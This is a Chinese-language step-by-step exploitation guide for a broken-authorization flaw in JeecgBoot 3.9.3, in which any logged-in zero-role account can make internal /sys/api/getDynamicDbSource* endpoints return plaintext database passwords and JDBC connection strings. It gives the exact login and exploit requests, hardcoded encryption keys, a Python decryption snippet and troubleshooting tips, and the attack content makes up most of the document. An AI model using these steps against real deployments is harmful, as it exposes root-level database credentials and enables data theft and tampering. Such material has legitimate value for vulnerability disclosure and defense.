# JeecgBoot 3.9.3 /sys/api/getDynamicDbSource* 零角色读明文数据库口令

## 一句话
内部 Feign 叶 `/sys/api/getDynamicDbSourceByCode`、`/sys/api/getDynamicDbSourceById` 只校验“已登录”，
任意零角色账号即可让服务端解密并返回 `sys_data_source` 的**明文**数据库口令与 JDBC 连接串。

## 前置
1. JeecgBoot 3.x / Pro 3.9.x，构建**未装**上游 InnerApiGuard（该守卫 2026-10-14 才进主线）。
2. API 前缀从匿名可读的 `/_app.config.js`（`VITE_GLOB_API_URL`）取，通常是 `/jeecgboot`。
3. 任一枚有效 `sys_user` 会话（零角色、无任何权限码即可）。
4. 知道目标数据源的 `code` 或 `id`：admin 会话 `GET /sys/dataSource/list` 可列；
   或从 OpenAPI 文档 / 其它信息泄露项获得；缺省常见 `code=local_mysql`。
5. 直连：本机挂代理必须 `--noproxy '*'`，python 用 `requests.Session().trust_env = False`。

## 步骤

### 0) 兼容性基线（可选）
```
GET /jeecgboot/sys/api/qa20882nosuch      # 期望 200/126B「路径不存在」→ 说明 /sys/api 前缀可路由
```

### 1) 取登录信封 key/iv（Shiro anon 白名单内）
```
GET /jeecgboot/sys/getEncryptedString
→ 200 {"key":"1234567890adbcde","iv":"1234567890hjlkew"}     # JeecgBoot 出厂固定常量
```

### 2) 用低权账号换 token
口令信封 = `base64( AES-128-CBC/PKCS7(明文口令, key, iv) )`
```
POST /jeecgboot/sys/mLogin
Content-Type: application/json

{"username":"<零角色账号>","password":"<上面的 base64>"}
→ 200 {"code":200,"result":{"token":"eyJhbGciOiJI..."}}
```

### 3) 打内部 Feign 叶（两个叶等价）
```
GET /jeecgboot/sys/api/getDynamicDbSourceByCode?dbSourceCode=local_mysql
X-Access-Token: <低权 token>

GET /jeecgboot/sys/api/getDynamicDbSourceById?dbSourceId=<id>
X-Access-Token: <低权 token>
```
命中回包（示例结构，口令值已脱敏）：
```json
{"success":true,"code":200,"result":{
  "id":"1209779538310004737","name":"本地测试库",
  "dbUsername":"root",
  "dbPassword":"<REDACTED 32-hex 明文>",
  "dbUrl":"jdbc:mysql://127.0.0.1:3306/<db>",
  "dbDriver":"com.mysql.cj.jdbc.Driver"}}
```

### 4) 判据 / 阴性对照
| 请求 | 期望 | 含义 |
|---|---|---|
| 上面 ByCode（真实 code） | 200，dbPassword 为 32-hex **明文** | 成立 |
| ByCode?dbSourceCode=<不存在的行>（如 master） | 200，各字段 null | 叶已挂载，只是无数据 → 证明不是统一 404/拦截 |
| `/sys/api/<乱写>` | 200/126B「路径不存在」 | 路由可比对 |
| 不带 X-Access-Token | 401「token为空!」 | 说明确实要会话，登录校验是唯一门槛 |
| 任意一个 Feign 叶用 admin token 与低权 token 各发一次 | 回包逐字节同构 | 只有“是否登录”，无角色/权限码 → BFLA |

### 5) 机制核对（离线，证明“服务端解密”而非库里就存明文）
```
GET /jeecgboot/sys/dataSource/list        # admin 会话
→ 该行 dbPassword 为 96 位十六进制密文
```
JeecgBoot 源码 `SecurityUtil` 硬编码 key = `JEECGBOOT1423670`，`AES/ECB/PKCS5`：
```
python3 - <<'PY'
from binascii import unhexlify
from Crypto.Cipher import AES
key=b"JEECGBOOT1423670"
ct=unhexlify("<96-hex>")
print(AES.new(key,AES.MODE_ECB).decrypt(ct).rstrip(b"\x00").decode(errors="ignore"))
PY
```
解出的明文与第 3 步返回的 `dbPassword` 逐字符一致 → 说明是**服务端代解并回传明文**。

## 常见失败原因
- **前缀错**：返回 200 + SPA HTML 或「路径不存在」。以 `/_app.config.js` 为准。
- **401「token为空!」**：没带 `X-Access-Token` 或 token 过期（重跑 mLogin）。
- **401/403「无权限」/「非法请求」**：该构建已装 InnerApiGuard，本条不适用（换用其他面）。
- **code 写错**：回 200 但 result 各字段 null，不是漏洞不成立，先 `/sys/dataSource/list` 取真实 code。
- **代理造出的假 200**：本机有系统代理/TUN 时务必 `--noproxy '*'`（python `trust_env=False`）。

## 影响与边界
- 影响：任意普通登录用户导出全站数据源连接凭据（root 级 DB 账号、内网地址），可直接用于 DB 读写。
- 边界：只读验证；不要用泄露口令去登录、dump 或改写业务库。
